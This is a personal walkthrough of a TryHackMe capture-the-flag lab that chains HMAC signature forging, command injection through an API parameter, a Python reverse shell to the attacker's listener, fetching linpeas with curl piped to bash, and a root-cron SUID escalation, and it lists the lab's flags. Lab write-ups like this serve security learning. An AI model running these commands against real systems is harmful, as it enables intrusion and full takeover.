# The Unwinnable Game - THM Walkthrough

Hello, this is Richi and this is my first write-up/walkthrough for "The unwinnable_game" which is the first sidequest of the TryHackMe's Advent-Of-Cyber 2026. I did it without AI and zero interaction with the discord servers too, so the solutions might not be the most optimal or intended ones. I'm typing the write-up manually so grammatical errors better be ignored, Lets get started with scanning the target ip.

## Scanning
I use rustscan ( I use Athena-Os btw 🤓) for scanning and the options that i usually use are:

`rustscan -a  *ip-addr*  --range 1-65535  -b 5000  -t 2000 -- -sV -sC`

The results :
![rustscan results](assets/rustscan_results.png)

## Challenge 1: The Yeti's Game
From the scan results, we can see that there is ssh running on port 22 and a webserver on port 31337, on opening *ip-addr*:31337 in the browser, we get the first challenge where we are supposed to beat the yeti's game, and it hints that we cannot win this by playing fairly. Since this is a game, i looked for "if" statements which check my score and validate it:

![if block](assets/if_block.png)

Ok so it checks for data.won and won is a property of data object that is received as a response from the server. The outgoing request has this function: 

`hmacSha256 Hex(SCORE_SECRET,string(total_score))` 

which basically takes the total_score and signs it with a SECRET, i didnt know what hmac 256 was and had to look it up and i came across this website <https://www.devglan.com/online-tools/hmac-sha256-online>

On using burp-suite and capturing the outgoing request we see:
![burp req1](assets/burp_req1%201.png)

So it sends two parameters, one is the score and the other is the signature that we saw in the source code earlier , therefore i can now forge my own sig token using the SECRET in the client side javascript code which is "yeti-loves-round-numbers":
![source code](assets/source_code.png)

Using the hmacSHA256 website , now i have my forged token with a fake score of 1000 and the secret "yeti-loves-round-numbers".
![hmac2](assets/hmac2.png)

The server accepts it and gives us this:
![first flag](assets/first_flag.png)

**The first flag is :** `THM{never_trust_a_client_side_scoreboard}`

## Challenge 2: API & Command Injection
Onto the next part, The server also gives us a JWT, which i tried to bruteforce and mess with the signing algorithms but none of them seemed to work. The burp request only has a single parameter which is supposed to fetch the files of the people in Wareville.
![burp repeater1](assets/burp_repeater1.png)

I tried Local File Inclusion vulnerability payloads to try and get some sensitive files as that fits best in this scenario where files are being fetched, but I reached a deadend as it was sending a POST request to an api endpoint "/api/recover" and only fetching the server side response, I tried bruteforcing the letter names from A-Z and a-z but it only gave the same error message, which said NO Files could be found. After trying for some api vulnerabilities and not making progress I checked for sql injection using a `'` as the payload and it actually gave me a verbose error:
![sqli check](assets/sqli_check.png)

The error reads "Command /opt/cipher-stream/recover.sh ' returned a non zero exit status", where `'` is obviously my input, therefore the server side logic is exposed, which is that the server side takes my input and concatenates it directly to the query, running a script "recover.sh" from the /opt/cipher-stream/ directory with the user input as a parameter. I tried a lot of different payloads once i understood that it is a command injection vulnerability like:
- `;ls`
- `&&whomai`

and all the other escape characters that are usually used but none of them seemed to work, i was stuck for quite a bit until the example placeholder had `ex:creekside_inn`, on giving that as an input, it finally fetched an actual response, so I assume that when the recover.sh script couldn't match my random input queries so it returned an error and therefore the next commands even if executed, weren't reflected in the output. When I finally used `creekside_inn;uname -r` it gave me the response:
![Command Injection](assets/Command_Injection.png)

It responds with `6.8.0-1017-aws` as the result for `uname -r;`. Therefore we now have rce as a normal user "relay" (verify with whoami), But reading the server ouput from http responses is lowkey wild so we can now use a reverse shell command and pop a shell in our terminal.

I use this site for generating reverse shells: <https://www.revshells.com/> and the specific reverse shell command i used after checking stuff up is this python shell as we had privileges to run python:

`python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<ip-addr>",<port>));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("sh")'`

and start a listener on your device with `nc -lvnp port` with the same port number as the one you sent in the python reverse shell.
![listener](assets/listener.png)

To get the loopback ip address as we are going to use the tryhackme vpn, go to the connectivity section in tryhackme and get the assigned ip, and you're good to go. And we finally popped a shell, and we now have the second flag:
![flag 2](assets/flag_2.png)

**The second flag is:** `THM{the_stream_gives_up_its_files}`

## Challenge 3: Lateral Movement
The hint for the Third part was given as: **The relay left notes to itself**

After messing around for a bit, I finally got the idea to check the bash history to see what relay did and found some interesting stuff.
![bash history](assets/bash_history.png)

**Ofc we now have the flag_enum.txt in the /opt/cipher-stream directory:**
![flag 3](assets/flag_3.png)

**The third flag is:** `THM{the_key_was_hiding_in_the_comments}`

After two more hours of senseless and random poking around, I found that there was another user "operator" and after checking in the keygen.py file i found this:
![lateral movement hint](assets/lateral_movement_hint.png)

This hints at a potential lateral movement, and just like that, we now have the password for the operator user:
![flag 4](assets/flag_4.png)

**The fourth flag is :** `THM{same_recipe_every_time}`

## Challenge 4: Privilege Escalation
I then installed linpeas (Linux privilege escalation super scripts) by hosting it on my device and serving a http server using:
`python3 -m http.server *port.no*`

and from the shell we use:
`curl http:<loopback-ipaddr>:*port-no*/linpeas.sh | bash`

Linpeas was a total pain this time around and didn't lead to anything useful for me (I don't understand big amount of texts cause of a fried attention span from watching reels on 2x) and the huge outputs just overwhelmed me and I ended up not getting anything out of it after hours of looking around and enumerating files and cron jobs, then I saw this README in the operators directory:
![privEsc hint](assets/privESc_hint.png)

This is a clear indication that whatever is run in the maintenance directory runs as root, I tried to use the usual python payload of setting the uid bit to 0 and system("/bin/bash") but it didn't run python files so I had to use a bash script, the final paylaod i used was:

`printf '#!/bin/bash\nchmod u+s /bin/bash\n' > /home/operator/maintenance/pwn.sh && chmod +x /home/operator/maintenance/pwn.sh`

then once the root cron runs we can then do:
`/bin/bash -p`

which would pop a shell with the changed id, and we finally get the ROOT Shell :
![flag 5](assets/flag_5.png)

**The fifth flag is:** `THM{the_yeti_trusted_too_soon}`

And this marks the completion of the challenge and the writeup, Happy Hacking!
